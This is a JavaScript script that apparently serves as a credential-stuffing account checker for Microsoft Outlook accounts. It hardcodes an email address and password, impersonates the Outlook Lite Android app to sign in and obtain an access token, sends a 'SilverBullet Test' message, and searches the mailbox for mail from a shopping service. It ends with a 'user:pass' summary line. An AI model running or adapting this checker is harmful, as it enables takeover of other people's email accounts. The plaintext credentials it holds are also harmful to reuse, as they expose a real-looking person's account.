import axios from 'axios';
import { v4 as uuidv4 } from 'uuid';
import { wrapper } from 'axios-cookiejar-support';
import { CookieJar } from 'tough-cookie';
import { load } from 'cheerio';

const jar = new CookieJar();
const client = wrapper(axios.create({ jar }));

const COID = uuidv4();
const USER = 'burkhartds@msn.com';
const PASS = 'Dec191993*';

const idpRes = await client.get(`https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress=${USER}`, {
  headers: {
    'X-OneAuth-AppName': 'Outlook Lite',
    'X-Office-Version': '3.11.0-minApi24',
    'X-CorrelationId': COID,
    'X-Office-Application': '145',
    'X-OneAuth-Version': '1.83.0',
    'X-Office-Platform': 'Android',
    'X-Office-Platform-Version': '28',
    'Enlightened-Hrd-Client': '0',
    'X-OneAuth-AppId': 'com.microsoft.outlooklite',
    'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 9; SM-G975N Build/PQ3B.190801.08041932)',
    'Host': 'odc.officeapps.live.com',
    'Connection': 'Keep-Alive',
    'Accept-Encoding': 'gzip'
  }
});

const responseBody = idpRes.data;

if (responseBody.includes('MSAccount')) {
  const authUrl = `https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?client_info=1&haschrome=1&login_hint=${USER}&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D`;

  const oauthRes = await client.get(authUrl, {
    headers: {
      'Host': 'login.microsoftonline.com',
      'Connection': 'keep-alive',
      'Upgrade-Insecure-Requests': '1',
      'User-Agent': 'Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0',
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
      'return-client-request-id': 'false',
      'client-request-id': '205740b4-7709-4500-a45b-b8e12f66c738',
      'x-ms-sso-ignore-sso': '1',
      'correlation-id': COID,
      'x-client-ver': '1.1.0+9e54a0d1',
      'x-client-os': '28',
      'x-client-sku': 'MSAL.xplat.android',
      'x-client-src-sku': 'MSAL.xplat.android',
      'X-Requested-With': 'com.microsoft.outlooklite',
      'Sec-Fetch-Site': 'none',
      'Sec-Fetch-Mode': 'navigate',
      'Sec-Fetch-User': '?1',
      'Sec-Fetch-Dest': 'document',
      'Accept-Encoding': 'gzip, deflate',
      'Accept-Language': 'en-US,en;q=0.9'
    }
  });

  const postUrlMatch = oauthRes.data.match(/urlPost:'([^']+)'/);
  const URL = postUrlMatch ? postUrlMatch[1] : null;
  const ppftMatch = oauthRes.data.match(/name="PPFT" id="i0327" value="([^"]+)"/);
  const PPFT = ppftMatch ? ppftMatch[1] : null;
  const AD = authUrl.split('haschrome=1')[0];
  const LOGIN = `i13=1&login=${USER}&loginfmt=${USER}&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd=${PASS}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT=${PPFT}&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960`;
  const CONTENT_LENGTH = Buffer.byteLength(LOGIN, 'utf-8');

  const loginCookies = await jar.getCookieString('https://login.live.com');

  let code = null;
  let loginPostRes = await client.post(URL, LOGIN, {
    headers: {
      'Host': 'login.live.com',
      'Connection': 'keep-alive',
      'Content-Length': CONTENT_LENGTH.toString(),
      'Cache-Control': 'max-age=0',
      'Upgrade-Insecure-Requests': '1',
      'Origin': 'https://login.live.com',
      'Content-Type': 'application/x-www-form-urlencoded',
      'User-Agent': 'Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0',
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
      'X-Requested-With': 'com.microsoft.outlooklite',
      'Sec-Fetch-Site': 'same-origin',
      'Sec-Fetch-Mode': 'navigate',
      'Sec-Fetch-User': '?1',
      'Sec-Fetch-Dest': 'document',
      'Referer': `${AD}haschrome=1`,
      'Accept-Encoding': 'gzip, deflate',
      'Accept-Language': 'en-US,en;q=0.9',
      'Cookie': loginCookies
    },
    maxRedirects: 0,
    validateStatus: status => status < 400 || status === 302
  });

  let maxHops = 5;
  while (!code && maxHops-- > 0) {
    if (loginPostRes.headers.location) {
      const location = loginPostRes.headers.location;
      const codeMatch = location.match(/code=([^&]+)/);
      if (codeMatch) {
        code = codeMatch[1];
        break;
      }
      loginPostRes = await client.get(location, {
        maxRedirects: 0,
        validateStatus: status => status < 400 || status === 302
      });
      continue;
    } else if (typeof loginPostRes.data === 'string' && loginPostRes.data.includes('<form')) {
      const $ = load(loginPostRes.data);
      const action = $('form').attr('action');
      const inputs = {};
      $('form input').each((i, el) => {
        inputs[$(el).attr('name')] = $(el).attr('value');
      });
      loginPostRes = await client.post(action, new URLSearchParams(inputs).toString(), {
        headers: {
          'Content-Type': 'application/x-www-form-urlencoded'
        },
        maxRedirects: 0,
        validateStatus: status => status < 400 || status === 302
      });
      continue;
    } else {
      break;
    }
  }

  if (!code) {
    if (loginPostRes.headers && loginPostRes.headers.location) {
      const codeMatch = loginPostRes.headers.location.match(/code=([^&]+)/);
      if (codeMatch) code = codeMatch[1];
    }
    if (!code && typeof loginPostRes.data === 'string') {
      const codeMatch = loginPostRes.data.match(/code=([^&"'>]+)/);
      if (codeMatch) code = codeMatch[1];
    }
  }

  const cookies = loginPostRes.headers['set-cookie'] || [];
  const mspcidCookie = cookies.find(c => c.startsWith('MSPCID='));
  const MSPCID = mspcidCookie ? mspcidCookie.split(';')[0].split('=')[1] : null;
  const CID = MSPCID ? MSPCID.toUpperCase() : null;

  const tokenRes = await client.post('https://login.microsoftonline.com/consumers/oauth2/v2.0/token',
    `client_info=1&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D&grant_type=authorization_code&code=${code}&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access`,
    {
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded'
      },
      maxRedirects: 0,
      validateStatus: status => status < 400 || status === 302
    }
  );

  const ATK = tokenRes.data.access_token;

  const profileRes = await client.get('https://substrate.office.com/profileb2/v2.0/me/V1Profile', {
    headers: {
      'User-Agent': 'Outlook-Android/2.0',
      'Pragma': 'no-cache',
      'Accept': 'application/json',
      'ForceSync': 'false',
      'Authorization': `Bearer ${ATK}`,
      'X-AnchorMailbox': `CID:${CID}`,
      'Host': 'substrate.office.com',
      'Connection': 'Keep-Alive',
      'Accept-Encoding': 'gzip'
    }
  });

  const Country = profileRes.data?.location ?? null;

  await client.post('https://outlook.live.com/owa/service.svc?action=SendItem&app=Mail',
    {
      __type: 'SendItemJsonRequest:#Exchange',
      Header: {
        RequestServerVersion: 'Exchange2015'
      },
      Body: {
        ItemIds: [],
        SaveItemToFolder: true,
        ReferenceItemId: null,
        MessageDisposition: 'SendAndSaveCopy',
        Items: [
          {
            __type: 'Message:#Exchange',
            Subject: 'SilverBullet Test',
            Body: {
              BodyType: 'Text',
              Value: 'hello'
            },
            ToRecipients: [
              {
                EmailAddress: {
                  Address: USER
                }
              }
            ]
          }
        ]
      }
    },
    {
      headers: {
        'authorization': `Bearer ${ATK}`,
        'x-owa-sessionid': COID,
        'x-owa-correlationid': COID,
        'User-Agent': 'Mozilla/5.0'
      }
    }
  );

  const startupDataRes = await client.post(
    `https://outlook.live.com/owa/${encodeURIComponent(USER)}/startupdata.ashx?app=Mini&n=0`,
    '',
    {
      headers: {
        'Host': 'outlook.live.com',
        'content-length': '0',
        'x-owa-sessionid': COID,
        'x-req-source': 'Mini',
        'authorization': `Bearer ${ATK}`,
        'user-agent': 'Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36',
        'action': 'StartupData',
        'x-owa-correlationid': COID,
        'ms-cv': 'YizxQK73vePSyVZZXVeNr+.3',
        'content-type': 'application/json; charset=utf-8',
        'accept': '*/*',
        'origin': 'https://outlook.live.com',
        'x-requested-with': 'com.microsoft.outlooklite',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        'referer': 'https://outlook.live.com/',
        'accept-encoding': 'gzip, deflate',
        'accept-language': 'en-US,en;q=0.9'
      }
    }
  );

  const raw = startupDataRes.data;
  const inboxMatch = raw.match(/DisplayName":"Inbox","TotalCount":(\d+),"/);
  const totalInboxMessages = inboxMatch ? parseInt(inboxMatch[1], 10) : null;
  const unreadMatch = raw.match(/"UnreadCount":(\d+),/);
  const totalUnreadMessages = unreadMatch ? parseInt(unreadMatch[1], 10) : null;
  const subjectMatch = raw.match(/"ConversationTopic":"(.*?)",/);
  const inboxSubjectOfStartupData = subjectMatch ? subjectMatch[1] : null;
  const inboxStatus = totalInboxMessages < 1 ? 'FREE' : 'HAS_MAIL';
  const K = 'noreply@shop.app';
  const searchRes = await client.post(
    'https://substrate.office.com/search/api/v2/query?n=124&cv=tNZ1DVP5NhDwG%2FDUCelaIu.124',
    {
      Cvid: '7ef2720e-6e59-ee2b-a217-3a4f427ab0f7',
      Scenario: { Name: 'owa.react' },
      TimeZone: 'Egypt Standard Time',
      TextDecorations: 'Off',
      EntityRequests: [
        {
          EntityType: 'Conversation',
          ContentSources: ['Exchange'],
          Filter: {
            Or: [
              { Term: { DistinguishedFolderName: 'msgfolderroot' } },
              { Term: { DistinguishedFolderName: 'DeletedItems' } }
            ]
          },
          From: 0,
          Query: { QueryString: K },
          RefiningQueries: null,
          Size: 25,
          Sort: [
            { Field: 'Score', SortDirection: 'Desc', Count: 3 },
            { Field: 'Time', SortDirection: 'Desc' }
          ],
          EnableTopResults: true,
          TopResultsCount: 3
        }
      ],
      AnswerEntityRequests: [
        {
          Query: { QueryString: K },
          EntityTypes: ['Event', 'File'],
          From: 0,
          Size: 10,
          EnableAsyncResolution: true
        }
      ],
      QueryAlterationOptions: {
        EnableSuggestion: true,
        EnableAlteration: true,
        SupportedRecourseDisplayTypes: [
          'Suggestion',
          'NoResultModification',
          'NoResultFolderRefinerModification',
          'NoRequeryModification',
          'Modification'
        ]
      },
      LogicalId: '446c567a-02d9-b739-b9ca-616e0d45905c'
    },
    {
      headers: {
        'User-Agent': 'Outlook-Android/2.0',
        'Pragma': 'no-cache',
        'Accept': 'application/json',
        'ForceSync': 'false',
        'Authorization': `Bearer ${ATK}`,
        'X-AnchorMailbox': `CID:${CID}`,
        'Host': 'substrate.office.com',
        'Connection': 'Keep-Alive',
        'Accept-Encoding': 'gzip'
      }
    }
  );
  const subjects = (searchRes.data?.EntityResponses?.[0]?.Entities ?? [])
    .map(entity => entity.ConversationTopic)
    .filter(Boolean);
  const inboxSubjectOfSearch = subjects[0] || null;
  const Count = searchRes.data?.EntityResponses?.[0]?.Total ?? 0;
  const keywordStatus = Count === 0 ? 'FREE' : 'SUCCESS';
  const summaryLine = `${USER}:${PASS} - Target Keyword [${K}] - Total Keyword Message ${Count}`;
} 